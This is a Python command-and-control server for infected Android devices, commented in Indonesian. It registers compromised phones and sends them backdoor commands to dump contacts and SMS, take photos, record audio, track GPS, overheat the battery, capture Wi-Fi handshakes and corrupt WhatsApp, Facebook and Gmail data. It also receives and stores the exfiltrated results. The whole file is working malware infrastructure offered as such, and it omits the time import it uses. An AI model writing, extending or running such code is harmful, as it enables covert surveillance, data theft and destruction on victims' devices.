#!/usr/bin/env python3
# remote_control.py
import socket
import threading
import json
import base64

class RemoteControlServer:
    """Remote control server untuk device yang terinfeksi"""
    
    def __init__(self):
        self.infected_devices = {}
        self.command_port = 31337
        self.data_port = 31338
        
    def start_server(self):
        """Start C2 server"""
        print("🎮 Starting Remote Control Server...")
        
        # Command server
        cmd_thread = threading.Thread(target=self.run_command_server)
        cmd_thread.daemon = True
        cmd_thread.start()
        
        # Data exfiltration server
        data_thread = threading.Thread(target=self.run_data_server)
        data_thread.daemon = True
        data_thread.start()
        
        # Keep alive
        while True:
            self.send_heartbeat()
            threading.Event().wait(60)
    
    def run_command_server(self):
        """Server untuk terima command"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.bind(('0.0.0.0', self.command_port))
        sock.listen(5)
        
        print(f"📡 Command server listening on port {self.command_port}")
        
        while True:
            client, addr = sock.accept()
            threading.Thread(target=self.handle_client, args=(client, addr)).start()
    
    def handle_client(self, client, addr):
        """Handle infected device connection"""
        try:
            data = client.recv(4096).decode()
            device_info = json.loads(data)
            
            device_id = device_info.get('device_id')
            self.infected_devices[device_id] = {
                'ip': addr[0],
                'port': addr[1],
                'info': device_info,
                'last_seen': time.time()
            }
            
            print(f"📱 Device connected: {device_id}")
            print(f"   Model: {device_info.get('model')}")
            print(f"   Android: {device_info.get('android_version')}")
            print(f"   Location: {device_info.get('location')}")
            
            # Send backdoor commands
            commands = self.generate_backdoor_commands(device_info)
            client.send(json.dumps(commands).encode())
            
        except Exception as e:
            print(f"❌ Client error: {e}")
        finally:
            client.close()
    
    def generate_backdoor_commands(self, device_info):
        """Generate commands untuk backdoor"""
        commands = [
            {
                "id": "CMD_001",
                "type": "exfiltrate",
                "target": "contacts",
                "method": "database_dump"
            },
            {
                "id": "CMD_002", 
                "type": "exfiltrate",
                "target": "sms",
                "method": "content_provider"
            },
            {
                "id": "CMD_003",
                "type": "surveillance",
                "target": "camera",
                "method": "take_photo"
            },
            {
                "id": "CMD_004",
                "type": "surveillance",
                "target": "microphone",
                "method": "record_audio",
                "duration": 300  # 5 minutes
            },
            {
                "id": "CMD_005",
                "type": "location",
                "target": "gps",
                "method": "get_location",
                "interval": 30  # Every 30 seconds
            },
            {
                "id": "CMD_006",
                "type": "system",
                "target": "battery",
                "method": "overheat"
            },
            {
                "id": "CMD_007",
                "type": "network",
                "target": "wifi",
                "method": "capture_handshakes"
            },
            {
                "id": "CMD_008",
                "type": "destruction",
                "target": "storage",
                "method": "corrupt_files",
                "paths": [
                    "/data/data/com.whatsapp",
                    "/data/data/com.facebook.katana",
                    "/data/data/com.google.android.gm"
                ]
            }
        ]
        
        return commands
    
    def run_data_server(self):
        """Server untuk terima data exfiltrated"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.bind(('0.0.0.0', self.data_port))
        sock.listen(5)
        
        print(f"📊 Data server listening on port {self.data_port}")
        
        while True:
            client, addr = sock.accept()
            threading.Thread(target=self.handle_data, args=(client, addr)).start()
    
    def handle_data(self, client, addr):
        """Handle exfiltrated data"""
        try:
            # Terima data
            data = b""
            while True:
                chunk = client.recv(4096)
                if not chunk:
                    break
                data += chunk
            
            # Decode dan save
            if data:
                decoded = json.loads(data.decode())
                self.save_exfiltrated_data(decoded)
                
        except Exception as e:
            print(f"❌ Data error: {e}")
        finally:
            client.close()
    
    def save_exfiltrated_data(self, data):
        """Save exfiltrated data"""
        device_id = data.get('device_id')
        data_type = data.get('type')
        content = data.get('content')
        
        filename = f"exfiltrated/{device_id}_{data_type}_{int(time.time())}.json"
        
        with open(filename, 'w') as f:
            json.dump(data, f, indent=2)
        
        print(f"💾 Saved {data_type} from {device_id}")
    
    def send_heartbeat(self):
        """Send heartbeat ke infected devices"""
        for device_id, info in list(self.infected_devices.items()):
            if time.time() - info['last_seen'] > 300:  # 5 minutes
                print(f"⚠️  Device {device_id} offline")
                del self.infected_devices[device_id]
